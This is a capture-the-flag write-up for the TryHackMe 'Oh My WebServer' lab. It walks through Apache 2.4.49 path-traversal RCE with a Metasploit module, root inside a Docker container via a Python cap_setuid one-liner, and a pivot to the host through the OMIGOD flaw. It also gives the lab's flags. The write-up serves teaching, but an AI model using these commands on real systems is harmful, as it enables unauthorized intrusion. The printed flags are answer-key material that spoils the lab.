# TryHackMe — Oh My WebServer

> **Apache Path Traversal RCE (CVE-2021-41773/42013) | Linux Capabilities Abuse | Docker Container Breakout | OMIGOD (CVE-2021-38647) Host RCE**

![Difficulty](https://img.shields.io/badge/Difficulty-Medium-orange)
![Focus](https://img.shields.io/badge/Focus-Privilege%20Escalation-blue?style=flat-square)
![Status](https://img.shields.io/badge/Status-Completed-success?style=flat-square)


> A two-stage box. An outdated Apache web server is vulnerable to a well-known path-traversal RCE, landing a shell inside a Docker container. A misconfigured Linux capability on Python grants root **inside** the container — but the real target is the underlying **host**, reached by pivoting across the Docker bridge network into a second critical CVE: "OMIGOD."

---

## 🗺️ Attack Path Summary

```
Nmap scan → Apache httpd 2.4.49 identified
        │
        ▼
Metasploit: exploit/multi/http/apache_normalize_path_rce
   (CVE-2021-42013 path traversal + mod_cgi RCE)
        │
        ▼
Meterpreter shell as "daemon" inside a Docker container
        │
        ▼
LinPEAS → python3.7 has cap_setuid+ep
        │
        ▼
python3 -c 'os.setuid(0); os.system("/bin/sh")' → root (in-container) → FLAG 1
        │
        ▼
Confirm Docker context → transfer static nmap binary
        │
        ▼
Scan Docker bridge gateway 172.17.0.1 (the host) → port 5986 open (OMI)
        │
        ▼
CVE-2021-38647 ("OMIGOD") unauthenticated RCE against the host
        │
        ▼
cat /root/root.txt via the exploit → FLAG 2 (true root, on the host)
```

---

## 1. Reconnaissance — Nmap Scan

```bash
nmap -sV -sC 10.49.191.65
```

<img width="773" height="347" alt="1" src="https://github.com/user-attachments/assets/cfa7ba52-546f-4bd5-8fc0-0d190653c7dd" />

**Results:**

|  Port  | Service |                                         Version                                            |
|--------|---------|--------------------------------------------------------------------------------------------|
| 22/tcp |   ssh   |                             OpenSSH 8.2p1 Ubuntu 4ubuntu0.3                                |
| 80/tcp |   http  | **Apache httpd 2.4.49** (Unix) — title: *"Consult - Business Consultancy Agency Template"* |

Apache **2.4.49** immediately stands out — it's the version affected by the infamous **CVE-2021-41773 / CVE-2021-42013** path traversal and remote code execution vulnerabilities disclosed in late 2021.

---

## 2. The Website

<img width="1201" height="633" alt="2" src="https://github.com/user-attachments/assets/77c4e305-4175-4b49-882b-13c41d4ae4ec" />

A generic business consultancy template — nothing of direct interest on the page itself. The vulnerable Apache version is the real way in.

---

## 3. Identifying and Preparing the Exploit

```
msf > search Apache 2.4.49
```

<img width="1040" height="344" alt="3" src="https://github.com/user-attachments/assets/94f954ca-46eb-41d6-bef2-d598a953c425" />

```
0  exploit/multi/http/apache_normalize_path_rce   2021-05-10   excellent  Apache 2.4.49/2.4.50 Traversal RCE
```

Selected the module and configured it:

<img width="784" height="585" alt="4" src="https://github.com/user-attachments/assets/524f4624-2001-4b17-8f46-416a9c4826d2" />

---

## 4. Exploitation

```
msf exploit(apache_normalize_path_rce) > run
```

<img width="907" height="561" alt="5" src="https://github.com/user-attachments/assets/e790f837-f40f-4c0b-9532-9bd5a5e21fb0" />

Remote code execution confirmed and a shell obtained as `daemon`. The hostname (`4a70924bafa0`, a hex container ID) is an early sign this target is **running inside a Docker container**.

---

## 5. Initial Enumeration

```bash
cd /home
ls -la
```

<img width="391" height="117" alt="6-1" src="https://github.com/user-attachments/assets/9671eb23-5bea-4a64-aac8-ac810e305804" />

No regular user home directories — only `.` and `..`.

```bash
cat /etc/passwd
```

<img width="698" height="363" alt="6-2" src="https://github.com/user-attachments/assets/162a7480-e9b8-434d-b36c-855a6975aa02" />

Only stock system accounts, no custom users — consistent with a minimal container image rather than a full VM.

---

## 6. Privilege Escalation Enumeration — LinPEAS

<img width="670" height="358" alt="7" src="https://github.com/user-attachments/assets/7755cf23-3ac9-4625-843b-195dda670776" />

### Finding a dangerous Linux capability

<img width="406" height="117" alt="8" src="https://github.com/user-attachments/assets/e6583c00-168a-43f8-8447-fa491167938a" />

```
Files with capabilities (limited to 50):
/usr/bin/python3.7 = cap_setuid+ep
```

The `python3.7` binary has the **`cap_setuid`** capability — enough to change its effective UID to root, regardless of who runs it.

---

## 7. Escalating to Root (Inside the Container)

```bash
python3 -c 'import os; os.setuid(0); os.system("/bin/sh")'
id
```

<img width="691" height="84" alt="9" src="https://github.com/user-attachments/assets/aa01381a-e2b4-41d7-a72a-3efd32deca3b" />

```
uid=0(root) gid=1(daemon) groups=1(daemon)
```

Root inside the container.

### Capturing the first flag


<img width="364" height="144" alt="10" src="https://github.com/user-attachments/assets/3d63ccf0-6860-4c0f-9cc3-38c950c92936" />

🚩 **Flag:** `THM{eacffefe1d2aafcc15e70dc2f07f7ac1}`

---

## 8. Confirming the Container Context

LinPEAS's own container-detection output confirms the suspicion:

<img width="1204" height="284" alt="11" src="https://github.com/user-attachments/assets/cfa28964-1bc2-4b49-b6ce-0f4f21aa1acc" />

```
Is this a container? ........... docker
Container ID .................. 4a70924bafa0
```

Root inside a container is not the end goal — the task now is to **pivot to the Docker host** using the container's network access.

---

## 9. Pivoting — Scanning the Docker Host

The container had no `nmap`, so a statically-linked binary was transferred in and used to scan the Docker bridge gateway (`172.17.0.1`), which typically corresponds to the underlying host:

<img width="736" height="455" alt="12" src="https://github.com/user-attachments/assets/264dcaae-471d-43a1-ad30-83e9a22ead7e" />

```
PORT     STATE  SERVICE
22/tcp   open   ssh
80/tcp   open   http
5986/tcp open   unknown
```

Port **5986** is notable — it's the standard HTTPS port for **Open Management Infrastructure (OMI)**, a Microsoft/Azure Linux management agent with a well-known critical, unauthenticated RCE: **CVE-2021-38647**, nicknamed **"OMIGOD."**

---

## 10. Exploiting OMIGOD (CVE-2021-38647) on the Host

<img width="699" height="272" alt="13" src="https://github.com/user-attachments/assets/fc111c7a-1eb9-4815-bf1c-726ace387737" />

The unauthenticated OMI RCE executes the command directly **as root on the underlying host**, returning the final flag in the response.

🚩 **Root flag:** `THM{7147ef1f36da9ae29529890a1b6011f}`

---



